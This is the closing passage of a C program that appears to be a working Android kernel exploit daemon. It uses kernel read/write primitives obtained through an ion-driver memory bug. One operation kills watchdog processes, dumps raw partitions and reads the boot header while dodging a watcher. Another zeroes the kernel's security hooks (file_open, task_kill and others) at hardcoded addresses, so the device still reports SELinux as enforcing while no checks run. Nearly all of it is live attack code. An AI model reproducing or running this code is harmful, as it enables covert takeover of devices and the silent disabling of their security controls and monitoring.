                /* v2.21b-r7: fin minus the /proc scan (which is a kill
                 * face). Host pre-resolves PIDs via its own shell ps,
                 * then fires fin2 with a kill list in arg:
                 *   fin2 872,862,873,703,699,1356
                 * daemon: kill each pid (pure kill() — proven safe
                 * surface), then IMMEDIATELY in-process expdb dump +
                 * literal dd boot header, same op, no poll gap. */
                {
                  int nk = 0, nf = 0;
                  char list[256];
                  snprintf(list, sizeof(list), "%s", arg);
                  char *save = NULL;
                  for (char *tok = strtok_r(list, ",", &save); tok;
                       tok = strtok_r(NULL, ",", &save)) {
                    pid_t p = (pid_t)atoi(tok);
                    if (p <= 1) { nf++; continue; }
                    if (kill(p, SIGKILL) == 0) {
                      nk++;
                      dprintf(g_out_fd, "FIN2 killed pid=%d\n", (int)p);
                    } else {
                      dprintf(g_out_fd, "FIN2 kill(%d) errno=%d\n",
                              (int)p, errno);
                    }
                  }
                  dprintf(g_out_fd, "FIN2-PHASE1 killed=%d skipped=%d\n",
                          nk, nf);
                  /* PHASE 2: in-process expdb dump, same op, no gap */
                  {
                    const char *src = "/dev/block/sdc4";  /* r8: raw node - bypass by-name watcher (run-37) */
                    const char *dst = "/data/local/tmp/expdb.img";
                    int in = open(src, O_RDONLY);
                    if (in < 0) {
                      dprintf(g_out_fd, "FIN2 expdb open errno=%d\n", errno);
                    } else {
                      int out = open(dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                      if (out < 0) {
                        dprintf(g_out_fd, "FIN2 dst open errno=%d\n", errno);
                      } else {
                        char buf[65536];
                        long long total = 0;
                        ssize_t r;
                        int64_t t0 = (int64_t)(mono_ns()/1000000ull);
                        while ((r = read(in, buf, sizeof(buf))) > 0) {
                          ssize_t off = 0;
                          while (off < r) {
                            ssize_t w = write(out, buf + off, r - off);
                            if (w <= 0) goto fin2_rw_fail;
                            off += w;
                          }
                          total += r;
                        }
                        if (r < 0) {
fin2_rw_fail:
                          dprintf(g_out_fd,
                                  "FIN2 expdb rw fail at %lld errno=%d\n",
                                  total, errno);
                        } else {
                          int64_t t1 = (int64_t)(mono_ns()/1000000ull);
                          dprintf(g_out_fd,
                                  "FIN2-EXPDB-DONE bytes=%lld ms=%lld -> %s\n",
                                  total, (long long)(t1 - t0), dst);
                        }
                        close(out);
                      }
                    }
                    close(in);
                  }
                  /* PHASE 3: literal dd boot header read (fork+exec face
                   * — if the killer is dead this survives and proves
                   * root shell semantics too) */
                  {
                    pid_t pid = fork();
                    if (pid == 0) {
                      dup2(g_out_fd, 1);
                      dup2(g_out_fd, 2);
                      execl("/system/bin/dd", "dd",
                            "if=/dev/block/sdc48",
                            "of=/data/local/tmp/boot_hdr.bin",
                            "bs=4096", "count=8", (char *)NULL);
                      _exit(127);
                    } else if (pid > 0) {
                      int cst = 0;
                      uint64_t wt0 = mono_ns();
                      int wr = 0;
                      while (mono_ns() - wt0 < 30000000000ull) {
                        wr = waitpid(pid, &cst, WNOHANG);
                        if (wr == pid) break;
                        if (wr < 0) { cst = -1; break; }
                        usleep(200000);
                      }
                      if (wr != pid) cst = -1;
                      dprintf(g_out_fd, "[fin2-dd] child exit=%d\n", cst);
                    }
                  }
                }
              } else if (!strcmp(op, "hookclear")) {
                /* v2.21: equivalent-permissive — zero the LSM hook heads
                 * (file_open/file_perm/task_kill + task_alloc walk gate)
                 * via the LIVE bridge. All security hooks then pass
                 * through; getenforce still prints Enforcing (ro byte)
                 * — recorded honestly. Head VA list from v2.17 runtime
                 * export + this build's static table. */
                static const struct { const char *n; uint64_t va; } hc[] = {
                  {"file_open", 0xFFFFFF80098A61B8ULL},
                  {"file_perm", 0xFFFFFF80098A60F8ULL},
                  {"task_kill", 0xFFFFFF80098A6348ULL},
                  {"bprm_check", 0xFFFFFF80098A5E08ULL},
                };
                for (unsigned i = 0; i < sizeof(hc)/sizeof(hc[0]); i++) {
                  uint64_t head = hc[i].va + g_slide;
                  uint64_t self = head;   /* empty-list form: head.next = &head */
                  if (kwrite(head, &self, 8) == 0)
                    dprintf(g_out_fd, "hook %s CLEARED (self-ref)\n", hc[i].n);
                  else
                    dprintf(g_out_fd, "hook %s WRITE-FAIL\n", hc[i].n);
                  fprintf(stderr, "[svc] hookclear %s %s\n", hc[i].n,
                          "issued");
                }
              } else {
                dprintf(g_out_fd,
                        "UNSUPPORTED: %s (ops: id/whoami/echo/probe/cat; "
                        "v2.21b bridge: kr/kw/dump/surg/hookclear/sh)\n", op);
              }
done_marker:
              dprintf(g_out_fd, "===DONE===\n");
            }
        }
      }
    }
  }
  return getuid() == 0 ? 0 : 2;

bridge_fail:
  fprintf(stderr, "[bridge] OP FAILED after head heal (or before) — head "
                  "state as printed above; NO close, NO exit (crash-#16 "
                  "discipline)\n");
  /* (v2.21b-r2 note: the old 'safe_stop' label folded here — every
   * post-open failure now flows through the LEAK+PARK tail below. */
  atomic_store(&g_done, 1);
  pthread_join(waiter, NULL);
  close(real_bfd);          /* REAL ion fops — always safe */
  fprintf(stderr, "[safe_stop] bfd=%d LEAKED, victim retired — PARKING "
                  "FOREVER (process never exits; pstore only if killed)\n",
          bfd);
  fflush(stderr);
  for (;;) sleep(3600);

safe_stop_leak:
  fprintf(stderr, "[leak] bfd=%d leaked (window wrecked) — PARKING FOREVER "
                  "per crash-#16 discipline (no exit; pstore only if "
                  "killed)\n", bfd);
  fprintf(stderr, "[diag] restage reqs=%d fails=%d (all kread/kwrite now "
                  "carry per-op retries: exhausted retries = copy drift "
                  "W'!=W; scattered mid-exhaustion recovery = tick race "
                  "wins)\n",
          atomic_load(&g_restage_reqs), atomic_load(&g_restage_fails));
  fflush(stderr);
  atomic_store(&g_done, 1);
  pthread_join(waiter, NULL);
  close(real_bfd);
  for (;;) sleep(3600);
}
